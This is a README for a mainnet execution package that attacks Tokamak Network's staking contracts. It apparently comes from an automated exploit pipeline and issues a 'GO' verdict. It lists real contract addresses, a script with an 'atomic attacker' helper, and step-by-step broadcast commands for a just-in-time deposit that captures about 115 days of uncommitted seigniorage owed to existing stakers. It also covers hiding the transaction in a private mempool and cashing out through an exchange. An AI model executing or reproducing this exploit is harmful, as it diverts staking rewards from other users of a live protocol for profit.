# EX-434 — Tokamak Network Staking JIT seigniorage capture — execution package (GO, maturity_gated)

**Verdict: GO — maturity_gated** (recommended 2,500 TON on `tokamak1`, maturity **12.92 days / 93,046 blocks**;
expected net **~$28.68** conservative at 1 gwei gas + 0.4% CEX trading + $4 fixed; ~$31.44 at live 0.23 gwei
basefee). Never broadcast without explicit `CONFIRM_BROADCAST=YES`; keys are read from env only.

## Files
- `TokamakJit.s.sol` — self-contained Foundry script (no forge-std, no key literals) containing
  `TokamakJit` (script) and `JitHelper` (atomic attacker).
  - `STAGE=preview` (default): read-only preflight (no key). Logs chain id, block, layer, coinage,
    `lastSeigBlock`, `lastCommitBlock`, `paused`, coinage supply, TOT balance, uncommitted U, commission,
    minimumAmount, operator balance, withdrawal delay, proposed amount, understated projected profit.
  - `STAGE=deploy`: deploys `JitHelper(LAYER2)` from `PRIVATE_KEY`; logs helper address.
  - `STAGE=attack`: requires `HELPER`; broadcasts `TON.approve(helper, amount)` then
    `helper.attack(amount)` = pull TON → `WTON.swapFromTON` → `DM.deposit(layer2, amount*1e9)` →
    `Candidate.updateSeigniorage()` → `DM.requestWithdrawal(layer2, coinageBal)` atomically.
  - `STAGE=claim`: requires `HELPER`; after 93,046 blocks broadcasts `helper.claim()` which calls
    `DM.processRequests(layer2, n, true)` and sends TON to caller.
  - Non-preview stages require env `CONFIRM_BROADCAST=YES` inside the script; `PRIVATE_KEY` only from env.
- `run.sh` — guarded runner; `--dry-run` default is preview; `--broadcast` requires `CONFIRM_BROADCAST=YES`,
  `PRIVATE_KEY`, `STAGE`, `RPC_URL`; uses `PRIVATE_RPC_URL` if set (Flashbots Protect/MEV Blocker).
- `submit.sh` — explicit broadcast wrapper with the same guards.
- `unsigned_tx.json` — unsigned templates: approve/attack/claim (+ optional 0x3610 operator dust gift).
- `foundry.toml` — solc 0.8.20, optimizer 200.

## Addresses (Ethereum mainnet, chain id 1; pin block 26,746,640, 2026-12-31T00:18:11Z)
| Role | Address |
|---|---|
| TON token (18dp) | `0x2be5e8c109e2197D077D13A82dAead6a9b3433C5` |
| WTON (27dp, 1:1 wrapper) | `0xc4A11aaf6ea915Ed7Ac194161d2fC9384F15bff2` |
| DepositManagerProxy (default impl 0x76C0..., requestWithdrawal routes to impl2 0x74bC...) | `0x0b58ca72b12F01FC05F8f252e226f3E2089BD00E` |
| SeigManagerProxy (`updateSeigniorage()` routes to V1_3 impl 0xce18...) | `0x0b55a0f463b6DEFb81c6063973763951712D0E5F` |
| TOT RefactorCoinageSnapshotProxy | `0x47e264ea9b229368aa90c331D3f4CBe0b4c0f01d` |
| `tokamak1` CandidateProxy | `0xf3B17FDB808c7d0Df9ACd24dA34700ce069007DF` |
| `tokamak1` RefactorCoinageSnapshotProxy | `0x02c3e229B25d9331cf91388688e4965590f30070` |
| SeigManager V1_3 impl (selector) | `0xce18C6F84F10881eA47A43AF7311A29bb116F628` |
| SeigManager V1_2 default impl | `0xb1958719b3Af9B4d85D93EFC5e317C97cCe9aBc4` |
| Layer2RegistryProxy | `0x7846c2248a7b4de77e9c2bae7fbb93bfc286837b` |
| Sibling `0x06D3` / `0x3610` / `0xC42C` (high-ratio layers) | see REPORT.md §6 |

## Exact commands (run from this `broadcast/` directory)
```bash
export RPC_URL=<Ethereum mainnet HTTP RPC>        # value only in your shell
# 1) read-only preflight (no key):
./run.sh --dry-run
# optional sibling preview: LAYER2=0x06D34f65869Ec94B3BA8c0E08BCEb532f65005E2 TON_AMOUNT_WEI=600000000000000000000 ./run.sh --dry-run

# 2) broadcast (only after accepting maturity and CEX exit):
export PRIVATE_RPC_URL=REDACTED       # Flashbots Protect private mempool
CONFIRM_BROADCAST=YES PRIVATE_KEY=${PRIVATE_KEY} STAGE=deploy ./submit.sh
# copy helper address from log, then:
CONFIRM_BROADCAST=YES PRIVATE_KEY=${PRIVATE_KEY} STAGE=attack HELPER=<helper> TON_AMOUNT_WEI=2500000000000000000000 ./submit.sh
# wait 93,046 blocks (~12.92 days; check block >= attackBlock+93046):
CONFIRM_BROADCAST=YES PRIVATE_KEY=${PRIVATE_KEY} STAGE=claim HELPER=<helper> ./submit.sh

# 3) exit TON -> USDT on XT.COM (no Ethereum DEX pool exists), then USDT -> ETH.
```
Env var names only: `RPC_URL`, `PRIVATE_RPC_URL`, `PRIVATE_KEY`, `STAGE`, `CONFIRM_BROADCAST`, `LAYER2`,
`TON_AMOUNT_WEI`, `HELPER`.

## Expected dry-run output (see `../evidence/broadcast_dryrun.log`, block 26,746,717)
```
chain_id: 1
layer2: 1391243127163355255350654776712979545148426815455  (tokamak1)
lastSeigBlock: 26738772
lastCommitBlock: 25909662
paused: 0
coinage_totalSupply_raw: 13054811039231233753607250643019118
tot_balance_layer2_raw: 14119567343886785451896898511520526
uncommitted_raw: 1064756304655551698289647868501408   (1,064,756.304655552 WTON)
commission_rate_ray: 25000000000000000000000000  (2.5%)
minimumAmount_raw: 1000000000000000000000000000000 (1000 WTON)
operator_coinage_balance_raw: 566875343342896720605122044305439 (566,875.34 WTON)
withdrawal_delay_blocks: 93046
proposed_ton_amount_wei: 2500000000000000000000 (2500 TON)
```

## Preflight / abort conditions
- Abort if `paused != 0`, `chain_id != 1`, `coinage_totalSupply/tot_balance` changed such that
  `tot_balance <= coinage_totalSupply` (no uncommitted U), `lastSeigBlock` or `lastCommitBlock` changed
  from expected (another commit consumed U), `commission_rate > 2.5e25`, or `operator_coinage_balance < minimumAmount`.
- Abort if contract code hashes/impl routing changed from `evidence/raw_block_and_code.json` /
  `evidence/raw_registry_and_routing.json`.
- Attack tx reverts if `lastSeigBlock >= block.number` or operator collateral below minimum; script checks
  `totBal > supply` and `opBal >= minimumAmount` before broadcasting.

## Private mempool / ordering
Ethereum mainnet: use **Flashbots Protect** `REDACTED` (or MEV Blocker
`https://rpc.mevblocker.io`) via `PRIVATE_RPC_URL`. The attack is a single atomic tx from the helper
(deposit + updateSeigniorage + requestWithdrawal); no external call can interleave between deposit and
commit. A public-mempool copycat can front-run the whole tx by calling `updateSeigniorage(tokamak1)` first
(consuming U for existing stakers) or by depositing a larger amount with higher tip; then our attack would
capture ~0 backlog and lock 2,500 TON for 12.9 days. Private submission hides the tx until inclusion.
`U` has been uncommitted since block 25,909,662 (~115 days), so no keeper is actively committing.
Fallback command if forge broadcast fails: `cast send --rpc-url REDACTED --private-key "$PRIVATE_KEY" <to> <calldata>`.

## Rollback / exit plan
- If attack tx lands: principal is locked in the withdrawal queue until `block >= attackBlock + 93,046`.
  There is no early exit. At maturity call `STAGE=claim`; helper receives TON and forwards to caller.
- If attack reverts: only gas lost (~$1-4); no TON spent (atomic).
- If a claim is missed: request stays pending indefinitely; call `claim()` any time after maturity.
- Exit: TON ERC-20 has **zero Ethereum DEX pools**; send TON to XT.COM (TOKAMAK/USDT) or Upbit/Bithumb
  (KRW), sell, withdraw/sell USDT for ETH. Budget 0.2% taker each side + fixed $4 withdrawal/off-ramp.
  If CEX withdrawal/deposit unavailable, do **not** attack.
- Worst-case loss: gas + any price move on 2,500 TON while locked (~$482 principal at risk; TON is
  1:1 redeemable for 1 WTON/TON through the protocol so no protocol loss unless pause/upgrade).

Explorer: `https://etherscan.io/address/0x0b58ca72b12F01FC05F8f252e226f3E2089BD00E`,
`https://etherscan.io/address/0xf3B17FDB808c7d0Df9ACd24dA34700ce069007DF`.
